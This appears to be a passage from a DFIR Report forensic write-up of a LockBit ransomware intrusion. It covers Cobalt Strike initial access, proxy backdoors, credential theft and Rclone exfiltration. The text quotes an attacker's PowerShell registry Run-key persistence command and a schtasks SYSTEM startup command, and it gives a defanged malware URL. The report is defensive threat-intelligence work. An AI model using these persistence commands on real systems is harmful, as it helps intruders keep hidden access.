<html>
<body>
<!--StartFragment--><header class="entry-header" style="box-sizing: inherit; display: block; margin-bottom: 15px; color: rgb(66, 66, 66); font-family: Arimo, &quot;Helvetica Neue&quot;, helvetica, arial, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><h1 class="entry-title" style="box-sizing: inherit; font-size: 20px; margin: 0px 0px 10px; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 600; line-height: 1.5; display: block; padding: 0px; position: relative;">Cobalt Strike and a Pair of SOCKS Lead to LockBit Ransomware</h1><div class="entry-meta" style="box-sizing: inherit; font-size: 13px; font-weight: bold;"><span class="posted-on" style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/" rel="bookmark" style="box-sizing: inherit; background-color: transparent; text-decoration: none; color: rgb(164, 164, 164); font-size: 14px; margin: 0px 6px 8px 0px; font-weight: normal; font-style: italic; text-transform: none;"><time class="entry-date published" datetime="2025-01-27T01:42:49+00:00" style="box-sizing: inherit;">January 27, 2025</time></a></span></div></header><div class="entry-content" style="box-sizing: inherit; counter-reset: footnotes 0; margin: 0px 0px 1.5em; color: rgb(66, 66, 66); font-family: Arimo, &quot;Helvetica Neue&quot;, helvetica, arial, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><h2 class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;">Key Takeaways</h2><ul class="wp-block-list" style="box-sizing: border-box; margin: 0px 0px 1.75em 1.3125em; padding: 0px 0px 0px 20px; list-style: disc;"><li style="box-sizing: inherit;">This intrusion began with the download and execution of a Cobalt Strike beacon that impersonated a Windows Media Configuration Utility.</li><li style="box-sizing: inherit;">The threat actor used Rclone to exfiltrate data from the environment. First they attempted FTP transfers, that failed, before moving to using<span> </span><a href="https://mega.io/" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">MEGA.io</a>. A day later they ran a second successful FTP exfiltration.</li><li style="box-sizing: inherit;">The threat actor created several persistent backdoors in the environment, using scheduled tasks, GhostSOCKS and SystemBC proxies, and Cobalt Strike command and control access.</li><li style="box-sizing: inherit;">LockBit ransomware was deployed across the environment on the 11th day of the intrusion.</li></ul><h2 class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2024/12/02/the-curious-case-of-an-egg-cellent-resume/#services" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">The DFIR Report Services</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Explore<span> </span><a href="https://store.thedfirreport.com/products/lockbit-ransomware-private-case-27138" target="_blank" rel="noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">this case</a><span> </span>in-depth with our hands-on DFIR Labs!</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"></p><ul class="wp-block-list" style="box-sizing: border-box; margin: 0px 0px 1.75em 1.3125em; padding: 0px 0px 0px 20px; list-style: disc;"><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/services/threat-intelligence/#threat-brief" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Private Threat Briefs</a>: 20+ private DFIR reports annually.</li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/services/threat-intelligence/#threat-feed" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Threat Feed</a>: Focuses on tracking Command and Control frameworks like Cobalt Strike, Metasploit, Sliver, etc.</li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/services/threat-intelligence/#all-intel" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">All Intel</a>: Includes everything from Private Threat Briefs and Threat Feed, plus private events, Threat Actor Insights reports, long-term tracking, data clustering, and other curated intel.</li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/services/detection-rules/" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Private Sigma Ruleset</a>: Features 170+ Sigma rules derived from 50+ cases, mapped to ATT&amp;CK with test examples.</li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/services/dfir-labs/" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">DFIR Labs</a>: Offers cloud-based, hands-on learning experiences, using real data, from real intrusions. Interactive labs are available with different difficulty levels and can be accessed on-demand, accommodating various learning speeds.</li></ul><h4 style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 20px;">Table of Contents:</h4><ul style="box-sizing: border-box; margin: 0px 0px 1.75em 1.3125em; padding: 0px 0px 0px 20px; list-style: disc;"><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#case-summary" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Case Summary</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#services" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Services</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#analysts" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Analysts</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#initial-access" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Initial Access</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#execution" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Execution</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#persistence" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Persistence</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#privilege-escalation" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Privilege Escalation</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#defense-evasion" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Defense Evasion</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#credential-access" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Credential Access</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#discovery" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Discovery</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#lateral-movement" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Lateral Movement</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#command-and-control" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Command and Control</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#exfiltration" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Exfiltration</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#impact" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Impact</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#timeline" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Timeline</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#diamond-model" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Diamond Model</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#indicators" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Indicators</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#detections" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">Detections</a></li><li style="box-sizing: inherit;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#mitre" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">MITRE ATT&amp;CK</a></li></ul><h2 id="case-summary" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#case-summary" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Case Summary</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">This intrusion began near the end of January 2024 when the user downloaded and executed a file using the same name (setup_wm.exe) and executable icon, as the legitimate Microsoft Windows Media Configuration Utility. This executable was a Cobalt Strike beacon and, once executed, an outbound connection was established.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Approximately 30 minutes after the initial execution, the Cobalt Strike beacon initiated discovery commands, starting with nltest to identify domain controllers. Due to the elevated permissions of the initially compromised user, the threat actor leveraged SMB and remote services to deploy two proxy tools—SystemBC and GhostSOCKS—onto a domain controller.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Windows Defender detected these tools on the domain controller, initially leading us to believe that both were blocked. However, while GhostSOCKS was successfully prevented, the SystemBC proxy remained active, establishing a command and control channel from the domain controller. The threat actor then continued their operations from the beachhead host, executing additional situational awareness commands. They then injected code into the WUAUCLT.exe process and then extracted credentials from the LSASS process.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The injected process was observed loading the Seatbelt and SharpView CLR modules into its memory space. Simultaneously, the threat actor established persistence by creating scheduled tasks to execute the SystemBC and GhostSOCKS proxies on the beachhead host.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Approximately an hour into the intrusion, the threat actor moved laterally to a file server by leveraging remote services with the same account used to execute the initial access file on the beachhead. This service deployed a Cobalt Strike PowerShell beacon, which communicated with a different command and control server than the one associated with the initial access malware.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">On the file server, the threat actor deployed the same proxy tools using identical scheduled tasks as those observed on the beachhead host. This enabled command and control communication via both the SystemBC and GhostSOCKS proxies. Shortly after, the threat actor initiated a RDP session to the file server through one of the established proxy tunnels.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor reviewed running processes using Task Manager before accessing the Local Group Policy Editor on the host. Evidence indicates they specifically examined the Windows Defender configurations. Just minutes after this activity, registry modifications to Windows Defender settings were observed, leading us to conclude that the threat actor made changes in the Local Group Policy Editor.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor explored file shares on the server and discovered a sensitive document containing stored credentials. Next, they attempted to deploy a Cobalt Strike PowerShell beacon to a backup server. When the initial attempt failed, they issued a remote WMI command from the beachhead host to disable Windows Defender real-time monitoring on the target server. Shortly after, they launched a new remote service for the Cobalt Strike beacon, which successfully established connections to the command and control server.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor continued their discovery efforts by initiating a remote PowerShell session to execute Active Directory reconnaissance commands. They also attempted to access the NTDS.dit file on the domain controller; however, Windows Defender appeared to have blocked this attempt. Meanwhile, on the file server, the threat actor executed a binary named check.exe, which conducted various discovery activities. This tool probed remote hosts, gathering information such as their availability, disk usage, and installed programs.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor accessed the backup server via RDP, where they reviewed backup configurations and deployed the GhostSOCKS proxy, setting up scheduled tasks for persistence. Following this, their activity paused for approximately two hours before resuming.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Around four hours after initial access, the threat actors began exfiltration activities. They were observed using Internet Explorer on the file server to access multiple temporary file-sharing sites. Although these sites are commonly used for staging payloads, no downloads were detected. This suggests that the threat actors were likely starting data exfiltration rather than retrieving additional tools.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">About 20 minutes after the initial exfiltration attempts, the threat actor transitioned to using Rclone for data exfiltration. Their initial efforts to exfiltrate data via FTP failed, as all connection attempts to their configured FTP server were unsuccessful. This apparent frustration led to a pause in their activity for several hours. Upon returning, they deployed a new GhostSOCKS binary on the file server, this time establishing persistence through a registry run key instead of the previously used scheduled tasks.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor made another attempt at exfiltration using Rclone, this time targeting Mega.io as the remote destination. A successful connection was established, and large-scale data exfiltration ensued, continuing uninterrupted for approximately 40 minutes.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">After a 15-hour lull, the threat actor resumed activity by reviewing DNS configurations within the DNS Manager on the domain controller. They then returned to the file server and reattempted exfiltration using Rclone with a newly configured FTP server. This time, the connection was successful, enabling continuous data transfers to the FTP server for approximately 16 hours. Concurrently, while the exfiltration was in progress, they accessed the backup server and executed a PowerShell script to extract stored credentials from the backup software’s database.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor remained largely dormant until the eleventh day, when they shifted focus to their final objective—ransomware deployment. They designated the backup server as a staging ground, dropping multiple batch scripts designed to automate the deployment process with built-in redundancies. Leveraging tools such as PsExec and BITSAdmin, they distributed the ransomware binary across remote hosts, executing it remotely via both WMI and PsExec. To facilitate the attack, they deployed additional scripts to disable Windows Defender and modify RDP settings across the network.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor systematically executed these scripts, deploying the ransomware binary ds.exe, which was identified as LockBit ransomware. They successfully propagated the ransomware across all Windows hosts within the environment, achieving a Time to Ransomware (TTR) of just under 239 hours—spanning 11 calendar days from initial access to full deployment.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">If you would like to get an email when we publish a new report, please subscribe<span> </span><a href="https://thedfirreport.com/subscribe/" target="_blank" rel="noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">here</a>.</p><h2 id="analysts" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#analysts" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Analysts</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Analysis and reporting completed by<span> </span><a href="https://x.com/r3nzsec" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">r3nzsec</a>,<span> </span><a href="https://x.com/MyDFIR" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">MyDFIR</a><span> </span>&amp;<span> </span><a href="https://x.com/MittenSec" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">MittenSec</a></p><h2 id="initial-access" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#initial-access" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Initial Access</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_001.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img fetchpriority="high" decoding="async" class="aligncenter size-full wp-image-41675" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_001.png" alt="" width="2370" height="636" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_001.png 2370w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_001-300x81.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_001-1024x275.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_001-768x206.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_001-1536x412.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_001-2048x550.png 2048w" sizes="(max-width: 2370px) 100vw, 2370px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The intrusion began during January 2024, with the execution of a file named setup_wm.exe, which was downloaded from the URL hxxps://accessservicesonline.com/setup_wm.exe</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_002.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img decoding="async" class="aligncenter size-full wp-image-41674" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_002.png" alt="" width="2232" height="1464" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_002.png 2232w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_002-300x197.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_002-1024x672.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_002-768x504.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_002-1536x1007.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_002-2048x1343.png 2048w" sizes="(max-width: 2232px) 100vw, 2232px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The file setup_wm.exe was a loader designed to deploy a Cobalt Strike beacon. The domain accessservicesonline[.]com, which hosted the malicious file, has been flagged by multiple security vendors as malicious and linked to activity associated with Cobalt Strike.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_003.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img decoding="async" class="aligncenter size-full wp-image-41673" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_003.png" alt="" width="3058" height="1396" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_003.png 3058w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_003-300x137.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_003-1024x467.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_003-768x351.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_003-1536x701.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_003-2048x935.png 2048w" sizes="(max-width: 3058px) 100vw, 3058px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto;"></a></p><h2 id="execution" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#execution" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Execution</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor used various means to execute malicious files. While they created scheduled tasks on several hosts with a means to maintain persistence, they also manually ran many of these to execute the various malicious proxy tools like SystemBC and GhostSOCKS.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_004.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41672" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_004.png" alt="" width="1915" height="637" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_004.png 1915w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_004-300x100.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_004-1024x341.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_004-768x255.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_004-1536x511.png 1536w" sizes="auto, (max-width: 1915px) 100vw, 1915px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Service execution was also widely used and is discussed in depth in the lateral movement section. Other observed execution patterns relied on WMI, batch scripts and Psexec which are covered in other sections specific to their use.</p><h2 id="persistence" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#persistence" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Persistence</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><strong style="box-sizing: inherit; font-weight: bold;">Scheduled Tasks</strong></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">We identified multiple scheduled tasks across several systems within the environment. These tasks were not limited to the beachhead host but were observed throughout the compromised network.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_005.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41671" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_005.png" alt="" width="1648" height="499" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_005.png 1648w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_005-300x91.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_005-1024x310.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_005-768x233.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_005-1536x465.png 1536w" sizes="auto, (max-width: 1648px) 100vw, 1648px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Example scheduled task configuration XML:</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_006.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41670" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_006.png" alt="" width="1112" height="1416" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_006.png 1112w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_006-236x300.png 236w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_006-804x1024.png 804w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_006-768x978.png 768w" sizes="auto, (max-width: 1112px) 100vw, 1112px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><strong style="box-sizing: inherit; font-weight: bold;">Registry Run Key</strong></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">As a second method of persistence, the threat actor utilized a “Run” key in the Windows registry to enable the automatic execution of a GhostSOCKS payload upon user login. This was accomplished through the following PowerShell command:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">powershell -WindowStyle hidden -Command "if (-Not (Test-Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\App')) { Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'App' -Value '%PUBLIC%\\Music\\svchosts.exe' }"
</pre><h2 id="privilege-escalation" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#privilege-escalation" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Privilege Escalation</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor utilized process injection techniques, such as injecting into WUAUCLT.exe, a legitimate process, to access critical system resources, including the LSASS memory space.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Additionally, the threat actor created and executed scheduled tasks under SYSTEM privileges to maintain persistence. For example, they deployed DLL files (svcmc.dll and svcmcc.dll) via scheduled tasks, ensuring their execution at system startup. These tasks were created and run using the following commands:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">schtasks /create /ru SYSTEM /sc ONSTART /tn Update2 /tr "cmd /c rundll32 %PUBLIC%\music\svcmc.dll, MainFunc" schtasks /run /TN Update2
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Furthermore, administrative privileges were leveraged during the lateral movement to execute a PowerShell-based Cobalt Strike payload on a file server. The threat actor also utilized SMB to transfer tools such as the SystemBC DLL and a Golang backdoor, both of which were executed through SYSTEM-level scheduled tasks.</p><h2 id="defense-evasion" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#defense-evasion" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Defense Evasion</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">To deceive the user, the loader mimicked the legitimate Microsoft Windows Media Configuration Utility by using the same file name and executable icon.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a 